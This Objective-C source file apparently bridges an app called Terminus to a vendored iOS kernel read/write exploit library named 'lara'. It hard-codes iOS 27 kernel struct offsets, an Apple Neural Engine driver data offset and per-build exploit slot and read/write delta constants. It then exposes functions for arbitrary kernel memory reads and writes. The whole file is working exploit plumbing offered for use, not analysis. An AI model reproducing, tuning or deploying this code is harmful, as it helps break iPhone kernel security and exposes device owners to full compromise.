#import "FacetLaraBridge.h"
#import <string.h>
#import <dispatch/dispatch.h>
#import <fcntl.h>
#import <unistd.h>
#import "../../lara/offsets.h"
#import "../../lara/offsets_profile.h"

// lara's libkrw symbols are renamed in FacetLaraVendor.m to avoid clashing with
// Terminus's public krw_* API.
extern int FacetLaraKRWInit(void);
extern void FacetLaraKRWFini(void);
extern int FacetLaraKReadBuf(uint64_t address, void *buffer, size_t size);
extern int FacetLaraKWriteBuf(uint64_t address, const void *buffer, size_t size);
extern void FacetLaraSetVerbose(int enabled);
extern void FacetLaraSetAutoUnload(int enabled);
extern void FacetLaraSetSeedSlide(uint64_t slide);

// Globals required by lara's libkrw.
lara_carrier_offsets_t gCarrierOffsets;
lara_profile_extra_t gProfileExtra;

// Only these seven process/task offsets are referenced by libkrw. They are
// XNU struct-layout constants for iOS 27 (same across H17 and H18 builds);
// they are not per-device addresses.
uint32_t off_proc_p_list_le_next = 0;
uint32_t off_proc_p_pid = 96;
uint32_t off_proc_p_proc_ro = 24;
uint32_t off_proc_p_textvp = 1336;
uint32_t off_proc_ro_p_ucred = 48;
uint32_t off_proc_ro_pr_task = 8;
uint32_t off_task_map = 40;

static BOOL gLaraReady = NO;
static NSString *gLaraLastError = @"";
static krw_log_block_t gLaraLogger = nil;
static NSRecursiveLock *gLaraLock = nil;
static int gLaraDurableLogFD = -1;
static uint64_t gLaraSlide = 0;
static uint64_t gLaraKernelBase = 0;
// g_ANEDriver is at AppleH16ANEInterface __DATA+0x55d0 on iOS 27 (verified
// against 24A435 and by the matching +0x55d8 code references on H17/H18).
uint64_t gFacetLaraGAnedriverStatic = 0;

void FacetLaraLogSink(const char *line) {
    if (!line) return;
    if (gLaraDurableLogFD < 0) {
        NSString *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
        NSString *path = [docs stringByAppendingPathComponent:@"Terminus-lara.log"];
        gLaraDurableLogFD = open(path.fileSystemRepresentation, O_WRONLY | O_CREAT | O_APPEND, 0644);
    }
    if (gLaraDurableLogFD >= 0) {
        char out[1100];
        int n = snprintf(out, sizeof(out), "%s\n", line);
        if (n > 0) {
            ssize_t ignored = write(gLaraDurableLogFD, out, (size_t)n);
            (void)ignored;
            fsync(gLaraDurableLogFD);
        }
    }
    if (!gLaraLogger) return;
    NSString *text = [NSString stringWithUTF8String:line];
    if (text) gLaraLogger(text);
}

static uint64_t FacetLaraTagMask(void) {
    return gProfileExtra.va_layout_valid ? gProfileExtra.va_tag_mask : 0xff00000000000000ULL;
}
uint32_t lara_profile_va_bits(void) { return gProfileExtra.va_bits ? gProfileExtra.va_bits : 39; }
bool lara_profile_is_wide_va(void) {
    if (gProfileExtra.va_layout_valid) return gProfileExtra.va_preserve_tag;
    return lara_profile_va_bits() >= 42;
}
uint64_t lara_profile_normalize_ptr(uint64_t raw) {
    if (!raw) return 0;
    uint32_t bits = lara_profile_va_bits();
    uint64_t mask, sign, ext;
    if (gProfileExtra.va_layout_valid) {
        mask = gProfileExtra.va_mask; sign = gProfileExtra.va_sign_bit;
        ext = gProfileExtra.va_sign_extend_mask;
    } else {
        if (bits < 32 || bits >= 64) return raw;
        mask = (1ULL << bits) - 1; sign = 1ULL << (bits - 1); ext = ~mask;
    }
    uint64_t v = raw & mask;
    if (v & sign) v |= ext;
    return v;
}
uint64_t lara_profile_preserve_ptr(uint64_t raw) {
    if (!raw) return 0;
    uint64_t canon = lara_profile_normalize_ptr(raw);
    if (lara_profile_is_wide_va() && lara_profile_is_kptr(canon)) {
        uint64_t tm = FacetLaraTagMask();
        uint64_t tag = raw & tm;
        if (tag) return (canon & ~tm) | tag;
    }
    return canon;
}
uint64_t lara_profile_preserve_tag(uint64_t raw, uint64_t resolved) {
    uint64_t canon = lara_profile_normalize_ptr(resolved);
    if (lara_profile_is_wide_va() && lara_profile_is_kptr(canon)) {
        uint64_t tm = FacetLaraTagMask();
        uint64_t tag = raw & tm;
        if (tag) return (canon & ~tm) | tag;
    }
    return canon;
}
bool lara_profile_is_kptr(uint64_t raw) {
    if (!raw) return false;
    uint64_t c = lara_profile_normalize_ptr(raw);
    if ((c & 0xffff000000000000ULL) != 0xffff000000000000ULL ||
        c == 0xffffffffffffffffULL) return false;
    if (lara_profile_is_wide_va()) {
        uint64_t tm = FacetLaraTagMask();
        return (raw & ~tm) == (c & ~tm);
    }
    return true;
}
bool lara_profile_is_kernel_va(uint64_t raw) {
    if (!lara_profile_is_kptr(raw)) return false;
    uint64_t c = lara_profile_normalize_ptr(raw);
    return (c >= 0xffffff8000000000ULL && c < 0xffffffff00000000ULL) ||
           (c >= 0xfffffe0000000000ULL && c < 0xfffffe8000000000ULL);
}
bool lara_profile_ready(void) { return gLaraReady; }

static void FacetLaraApplyGeometryA(void) {
    gProfileExtra.at_slots_x20_lo = 365;
    gProfileExtra.at_slots_x20_hi = 366;
    gProfileExtra.at_slots_x21_lo = 363;
    gProfileExtra.at_slots_x21_hi = 364;
    gProfileExtra.at_slots_x28_lo = 293;
    gProfileExtra.at_slots_x28_hi = 294;
    gProfileExtra.at_slots_x20_add = 369;
    gProfileExtra.at_slots_x28_add = 297;
    gProfileExtra.at_read_resource_offset = 160;
    gProfileExtra.at_read_pointer_offset = 112;
    gProfileExtra.at_read_final_offset = 7976;
    gProfileExtra.at_read_v_sub = 112;
    gProfileExtra.at_read_delta20 = 8;
    gProfileExtra.at_read_delta28 = 4294959488;
    gProfileExtra.at_read_out_offset = 128;
    gProfileExtra.at_benign_v64_low = 1;
    gProfileExtra.at_benign_v64_high = 1;
    gProfileExtra.at_benign_delta20 = 176;
    gProfileExtra.at_benign_delta28 = 8;
    gProfileExtra.at_write_delta28 = 24;
    gProfileExtra.at_write_delta20 = 0;
    gProfileExtra.po_r_p_x21_lo = 16772;
    gProfileExtra.po_r_p_x21_hi = 17080;
    gProfileExtra.po_r_p_x20_add = 17388;
    gProfileExtra.po_r_p_x28_add = 17696;
    gProfileExtra.po_r_v64_lo = 16828;
    gProfileExtra.po_r_v64_hi = 17136;
    gProfileExtra.po_r_delta20 = 17472;
    gProfileExtra.po_r_delta28 = 17780;
    gProfileExtra.po_w_p_x20_lo = 16772;
    gProfileExtra.po_w_p_x20_hi = 17080;
    gProfileExtra.po_w_p_x21_lo = 17388;
    gProfileExtra.po_w_p_x21_hi = 17696;
    gProfileExtra.po_w_p_x28_add = 18004;
    gProfileExtra.po_w_p_x20_add = 18312;
    gProfileExtra.po_w_x20_lo_value = 16828;
    gProfileExtra.po_w_x20_lo_zero = 16856;
    gProfileExtra.po_w_x20_hi_value = 17136;
    gProfileExtra.po_w_x20_hi_zero = 17164;
    gProfileExtra.po_w_x21_lo_value = 17444;
    gProfileExtra.po_w_x21_lo_zero = 17472;
    gProfileExtra.po_w_x21_hi_value = 17752;
    gProfileExtra.po_w_x21_hi_zero = 17780;
    gProfileExtra.po_w_x28_add_zero = 18060;
    gProfileExtra.po_w_x28_add_value = 18088;
    gProfileExtra.po_w_x20_add_zero = 18368;
    gProfileExtra.po_w_x20_add_zero2 = 18396;
}
static void FacetLaraApplyGeometryB(void) {
    gProfileExtra.at_slots_x20_lo = 369;
    gProfileExtra.at_slots_x20_hi = 370;
    gProfileExtra.at_slots_x21_lo = 367;
    gProfileExtra.at_slots_x21_hi = 368;
    gProfileExtra.at_slots_x28_lo = 297;
    gProfileExtra.at_slots_x28_hi = 298;
    gProfileExtra.at_slots_x20_add = 373;
    gProfileExtra.at_slots_x28_add = 301;
    gProfileExtra.at_read_resource_offset = 160;
    gProfileExtra.at_read_pointer_offset = 112;
    gProfileExtra.at_read_final_offset = 8032;
    gProfileExtra.at_read_v_sub = 112;
    gProfileExtra.at_read_delta20 = 8;
    gProfileExtra.at_read_delta28 = 4294959432;
    gProfileExtra.at_read_out_offset = 128;
    gProfileExtra.at_benign_v64_low = 1;
    gProfileExtra.at_benign_v64_high = 1;
    gProfileExtra.at_benign_delta20 = 176;
    gProfileExtra.at_benign_delta28 = 8;
    gProfileExtra.at_write_delta28 = 24;
    gProfileExtra.at_write_delta20 = 0;
    gProfileExtra.po_r_p_x21_lo = 16772;
    gProfileExtra.po_r_p_x21_hi = 17080;
    gProfileExtra.po_r_p_x20_add = 17388;
    gProfileExtra.po_r_p_x28_add = 17696;
    gProfileExtra.po_r_v64_lo = 16828;
    gProfileExtra.po_r_v64_hi = 17136;
    gProfileExtra.po_r_delta20 = 17472;
    gProfileExtra.po_r_delta28 = 17780;
    gProfileExtra.po_w_p_x20_lo = 16772;
    gProfileExtra.po_w_p_x20_hi = 17080;
    gProfileExtra.po_w_p_x21_lo = 17388;
    gProfileExtra.po_w_p_x21_hi = 17696;
    gProfileExtra.po_w_p_x28_add = 18004;
    gProfileExtra.po_w_p_x20_add = 18312;
    gProfileExtra.po_w_x20_lo_value = 16828;
    gProfileExtra.po_w_x20_lo_zero = 16856;
    gProfileExtra.po_w_x20_hi_value = 17136;
    gProfileExtra.po_w_x20_hi_zero = 17164;
    gProfileExtra.po_w_x21_lo_value = 17444;
    gProfileExtra.po_w_x21_lo_zero = 17472;
    gProfileExtra.po_w_x21_hi_value = 17752;
    gProfileExtra.po_w_x21_hi_zero = 17780;
    gProfileExtra.po_w_x28_add_zero = 18060;
    gProfileExtra.po_w_x28_add_value = 18088;
    gProfileExtra.po_w_x20_add_zero = 18368;
    gProfileExtra.po_w_x20_add_zero2 = 18396;
}

FOUNDATION_EXPORT BOOL FacetLaraInitialize(const KRWTargetProfile *profile,
                                           uint64_t slide,
                                           krw_log_block_t logger,
                                           NSString **error) {
    static dispatch_once_t once;
    dispatch_once(&once, ^{ gLaraLock = [NSRecursiveLock new]; });
    [gLaraLock lock];
    @try {
        gLaraLogger = logger;
        gLaraReady = NO;
        gLaraLastError = @"";
        gLaraSlide = slide;
        gLaraKernelBase = profile ? profile->staticKernelBase + slide : 0;
        memset(&gProfileExtra, 0, sizeof(gProfileExtra));
        memset(&gCarrierOffsets, 0, sizeof(gCarrierOffsets));
        if (!profile || !profile->staticKernelBase || !profile->textExecBase ||
            !profile->imageSize || !profile->allproc || !profile->aneDataBase) {
            gLaraLastError = @"dynamic profile missing kernel/allproc/ANE-data fields";
            if (error) *error = gLaraLastError;
            return NO;
        }
        gProfileExtra.static_kernel_base = profile->staticKernelBase;
        gProfileExtra.text_exec_base = profile->textExecBase;
        gProfileExtra.image_size = profile->imageSize;
        gProfileExtra.allproc = profile->allproc;
        gFacetLaraGAnedriverStatic = profile->aneDataBase ? profile->aneDataBase + 0x55d0ULL : 0;
        gProfileExtra.ane_frame_size = 688;
        gProfileExtra.vm_map_pmap = 0x58;
        gProfileExtra.hwx_cpusubtype = profile->hwxCPUSubtype;
        gProfileExtra.ane_template_valid = true;
        gProfileExtra.va_layout_valid = true;
        gProfileExtra.va_top_byte_tag = true;
        gProfileExtra.va_tag_bits = 8;
        gProfileExtra.va_tag_mask = 0xff00000000000000ULL;
        gProfileExtra.va_tag_shift = 56;
        gProfileExtra.va_canonical_top_byte = 0xff;
        if (profile->hwxCPUSubtype == 9) {
            // iPhone17 (H17) retains the 39-bit classic layout and does not
            // preserve top-byte tags. H18/Air uses the 42-bit wide layout.
            gProfileExtra.va_bits = 39;
            gProfileExtra.va_mask = 0x7fffffffffULL;
            gProfileExtra.va_sign_bit = 0x4000000000ULL;
            gProfileExtra.va_sign_extend_mask = 0xffffff8000000000ULL;
            gProfileExtra.va_preserve_tag = false;
        } else {
            gProfileExtra.va_bits = 42;
            gProfileExtra.va_mask = 0x3ffffffffffULL;
            gProfileExtra.va_sign_bit = 0x20000000000ULL;
            gProfileExtra.va_sign_extend_mask = 0xfffffc0000000000ULL;
            gProfileExtra.va_preserve_tag = true;
        }
        gProfileExtra.va_kernel_lo[0] = 0xffffff8000000000ULL;
        gProfileExtra.va_kernel_hi[0] = 0xffffffff00000000ULL;
        gProfileExtra.va_kernel_lo[1] = 0xfffffe0000000000ULL;
        gProfileExtra.va_kernel_hi[1] = 0xfffffe8000000000ULL;
        gProfileExtra.va_kernel_range_count = 2;
        NSString *build = profile->build ? [NSString stringWithUTF8String:profile->build] : @"";
        if ([build hasPrefix:@"24B"]) FacetLaraApplyGeometryB();
        else FacetLaraApplyGeometryA();

        FacetLaraSetSeedSlide(slide);
        FacetLaraSetVerbose(1);
        FacetLaraSetAutoUnload(1);
        int rc = FacetLaraKRWInit();
        if (rc != 0) {
            gLaraLastError = [NSString stringWithFormat:@"lara init failed rc=%d", rc];
            if (error) *error = gLaraLastError;
            return NO;
        }
        gLaraReady = YES;
        return YES;
    } @finally {
        [gLaraLock unlock];
    }
}

FOUNDATION_EXPORT void FacetLaraDeinitialize(void) {
    [gLaraLock lock];
    @try {
        if (gLaraReady) {
            FacetLaraKRWFini();
        }
    } @finally {
        gLaraReady = NO;
        gLaraLastError = @"";
        [gLaraLock unlock];
    }
}

FOUNDATION_EXPORT BOOL FacetLaraIsReady(void) {
    [gLaraLock lock];
    @try { return gLaraReady; } @finally { [gLaraLock unlock]; }
}
FOUNDATION_EXPORT uint64_t FacetLaraSlide(void) {
    [gLaraLock lock];
    @try { return gLaraSlide; } @finally { [gLaraLock unlock]; }
}
FOUNDATION_EXPORT int FacetLaraRead(uint64_t address, void *output, size_t size) {
    [gLaraLock lock];
    @try {
        if (!gLaraReady) return -1;
        return FacetLaraKReadBuf(address, output, size);
    } @finally { [gLaraLock unlock]; }
}
FOUNDATION_EXPORT int FacetLaraWrite(uint64_t address, const void *input, size_t size) {
    [gLaraLock lock];
    @try {
        if (!gLaraReady) return -1;
        return FacetLaraKWriteBuf(address, input, size);
    } @finally { [gLaraLock unlock]; }
}
FOUNDATION_EXPORT NSString *FacetLaraLastError(void) {
    [gLaraLock lock];
    @try { return gLaraLastError ?: @""; } @finally { [gLaraLock unlock]; }
}
FOUNDATION_EXPORT KRWInfo FacetLaraInfo(void) {
    KRWInfo info = {0};
    [gLaraLock lock];
    @try {
        if (!gLaraReady) return info;
        info.kernelSlide = gLaraSlide;
        info.kernelBase = gLaraKernelBase;
        info.capabilities = KRWCapabilityBootKCRead | KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO | KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite | KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO | KRWCapabilityPersistentLifecycle;
        info.primitiveReadSize = sizeof(uint64_t);
        info.sourceGuardSize = 0x30;
        info.readableBase = 0xffffff8000000000ULL;
        info.readableSize = 0x00007fffffffffffULL;
    } @finally { [gLaraLock unlock]; }
    return info;
}
